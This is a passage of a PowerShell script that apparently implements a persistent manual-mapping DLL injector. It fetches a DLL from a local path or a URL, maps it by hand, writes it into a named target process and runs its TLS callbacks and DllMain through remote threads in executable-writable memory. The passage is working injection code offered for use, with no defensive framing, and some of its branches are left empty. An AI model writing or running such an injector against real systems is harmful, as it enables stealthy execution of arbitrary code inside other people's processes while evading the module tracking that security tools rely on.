        [IntPtr]::Zero,
        [UIntPtr][uint64]$stubBytes.Length,
        ([PersistentManualMapperWin32]::MEM_COMMIT -bor [PersistentManualMapperWin32]::MEM_RESERVE),
        [PersistentManualMapperWin32]::PAGE_EXECUTE_READWRITE
    )
    if ($stubAddr -eq [IntPtr]::Zero) {
        throw "VirtualAllocEx failed for stub: $Label"
    }

    try {
        $written = [UIntPtr]::Zero
        if (-not [PersistentManualMapperWin32]::WriteProcessMemory($ProcessHandle, $stubAddr, $stubBytes, [UIntPtr][uint64]$stubBytes.Length, [ref]$written)) {
            throw "WriteProcessMemory failed for stub: $Label"
        }

        $tid = 0
        $hThread = [PersistentManualMapperWin32]::CreateRemoteThread(
            $ProcessHandle,
            [IntPtr]::Zero,
            [UIntPtr]::Zero,
            $stubAddr,
            [IntPtr]::Zero,
            0,
            [ref]$tid
        )
        if ($hThread -eq [IntPtr]::Zero) {
            throw "CreateRemoteThread failed for stub: $Label"
        }

        $exitCode = 0
        try {
            $waitRes = [PersistentManualMapperWin32]::WaitForSingleObject($hThread, [PersistentManualMapperWin32]::INFINITE)
            if ($waitRes -ne [PersistentManualMapperWin32]::WAIT_OBJECT_0) {
                throw ("WaitForSingleObject failed for stub {0}: 0x{1:X8}" -f $Label, $waitRes)
            }
            [PersistentManualMapperWin32]::GetExitCodeThread($hThread, [ref]$exitCode) | Out-Null
            Write-Host ("[{0}] thread exit code: {1} (0x{1:X8})" -f $Label, $exitCode)
        } finally {
            [PersistentManualMapperWin32]::CloseHandle($hThread) | Out-Null
        }

        return $exitCode
    } finally {
        [PersistentManualMapperWin32]::VirtualFreeEx($ProcessHandle, $stubAddr, [UIntPtr]::Zero, [PersistentManualMapperWin32]::MEM_RELEASE) | Out-Null
    }
}

function Invoke-MappedTlsCallbacks {
    param(
        [byte[]]$MappedImage,
        $PeInfo,
        [IntPtr]$ProcessHandle,
        [uint64]$RemoteBaseU64
    )

    if (-not $PeInfo.TlsDir -or $PeInfo.TlsDir.Rva -eq 0 -or $PeInfo.TlsDir.Size -lt 40) {

        return
    }

    $tlsOff = [int]$PeInfo.TlsDir.Rva
    if (($tlsOff + 32) -gt $MappedImage.Length) {

        return
    }

    $callbacksVa = Read-U64 -Buffer $MappedImage -Offset ($tlsOff + 24)


    if ($callbacksVa -eq 0) {

        return
    }

    $imgSizeU64 = [uint64]$PeInfo.SizeOfImage
    $callbacksRvaU64 = [uint64]0
    $resolved = $false

    if ($callbacksVa -ge $RemoteBaseU64 -and $callbacksVa -lt ($RemoteBaseU64 + $imgSizeU64)) {
        $callbacksRvaU64 = $callbacksVa - $RemoteBaseU64
        $resolved = $true
    } elseif ($callbacksVa -ge $PeInfo.ImageBasePref -and $callbacksVa -lt ($PeInfo.ImageBasePref + $imgSizeU64)) {
        $callbacksRvaU64 = $callbacksVa - $PeInfo.ImageBasePref
        $resolved = $true
    }

    if (-not $resolved) {

        return
    }

    $cbIdx = 0
    while ($true) {
        $slotOffU64 = $callbacksRvaU64 + ([uint64]$cbIdx * 8)
        if (($slotOffU64 + 8) -gt [uint64]$MappedImage.Length) {
            break
        }

        $cbFuncVa = Read-U64 -Buffer $MappedImage -Offset ([int]$slotOffU64)
        Write-Host ("  TLS Callback Slot[{0}] at RVA 0x{1:X8} -> VA 0x{2:X16}" -f $cbIdx, $slotOffU64, $cbFuncVa)

        if ($cbFuncVa -eq 0) {
            break
        }

        Invoke-RemoteFunctionStub `
            -ProcessHandle $ProcessHandle `
            -ModuleBaseVa $RemoteBaseU64 `
            -TargetFunctionVa $cbFuncVa `
            -ReasonForCall ([PersistentManualMapperWin32]::DLL_PROCESS_ATTACH) `
            -Label ("TLS Callback[{0}]" -f $cbIdx) | Out-Null

        $cbIdx++
    }
}

[byte[]]$rawPeBytes = $null
[byte[]]$mappedImage = $null
$hProc = [IntPtr]::Zero
$remoteBase = [IntPtr]::Zero
$keepRemoteImage = $false

try {
    $rawPeBytes = Get-DllBytesFromSource -LocalPath $LocalDllPath -Url $DllUrl

    $peInfo = Parse-Pe32Plus -Buffer $rawPeBytes

    $mappedImage = Build-MappedImageBuffer -RawPeBytes $rawPeBytes -PeInfo $peInfo

    $targetProc = Get-Process -Name $TargetName -ErrorAction Stop | Select-Object -First 1

    $hProc = [PersistentManualMapperWin32]::OpenProcess(
        [PersistentManualMapperWin32+ProcessAccess]::AllStandard,
        $false,
        $targetProc.Id
    )
    if ($hProc -eq [IntPtr]::Zero) {
        throw ("OpenProcess failed for PID {0} (LastError={1})" -f $targetProc.Id, [System.Runtime.InteropServices.Marshal]::GetLastWin32Error())
    }

    $remoteBase = [PersistentManualMapperWin32]::VirtualAllocEx(
        $hProc,
        [IntPtr]::Zero,
        [UIntPtr][uint64]$peInfo.SizeOfImage,
        ([PersistentManualMapperWin32]::MEM_COMMIT -bor [PersistentManualMapperWin32]::MEM_RESERVE),
        [PersistentManualMapperWin32]::PAGE_READWRITE
    )
    if ($remoteBase -eq [IntPtr]::Zero) {
        throw ("VirtualAllocEx failed for image size 0x{0:X8} (LastError={1})" -f $peInfo.SizeOfImage, [System.Runtime.InteropServices.Marshal]::GetLastWin32Error())
    }

    $keepRemoteImage = $true
    $remoteBaseU64 = [uint64]$remoteBase.ToInt64()
    $delta = [int64]($remoteBaseU64 - $peInfo.ImageBasePref)

    Apply-BaseRelocations -MappedImage $mappedImage -PeInfo $peInfo -Delta $delta
    Resolve-ImportAddressTable -MappedImage $mappedImage -PeInfo $peInfo -ProcessHandle $hProc

    $written = [UIntPtr]::Zero
    if (-not [PersistentManualMapperWin32]::WriteProcessMemory($hProc, $remoteBase, $mappedImage, [UIntPtr][uint64]$mappedImage.Length, [ref]$written)) {
        throw ("WriteProcessMemory failed for mapped image (LastError={0})" -f [System.Runtime.InteropServices.Marshal]::GetLastWin32Error())
    }
    Apply-RemoteSectionProtections -ProcessHandle $hProc -RemoteBaseU64 $remoteBaseU64 -PeInfo $peInfo

    if (-not $SkipFunctionTable) {

    } else {

    }

    if (-not $SkipTlsCallbacks) {
    } else {

    }

    if ($peInfo.EntryPointRva -ne 0) {
        $entryVa = $remoteBaseU64 + [uint64]$peInfo.EntryPointRva
        Invoke-RemoteFunctionStub `
            -ProcessHandle $hProc `
            -ModuleBaseVa $remoteBaseU64 `
            -TargetFunctionVa $entryVa `
            -ReasonForCall ([PersistentManualMapperWin32]::DLL_PROCESS_ATTACH) `
            -Label "EntryPoint (DllMain)" | Out-Null
    } else {

    }
} finally {
    if (-not $keepRemoteImage -and $remoteBase -ne [IntPtr]::Zero -and $hProc -ne [IntPtr]::Zero) {
        [PersistentManualMapperWin32]::VirtualFreeEx($hProc, $remoteBase, [UIntPtr]::Zero, [PersistentManualMapperWin32]::MEM_RELEASE) | Out-Null
    }
    if ($rawPeBytes) { [Array]::Clear($rawPeBytes, 0, $rawPeBytes.Length) }
    if ($mappedImage) { [Array]::Clear($mappedImage, 0, $mappedImage.Length) }
    if ($hProc -ne [IntPtr]::Zero) {
        [PersistentManualMapperWin32]::CloseHandle($hProc) | Out-Null
    }
}
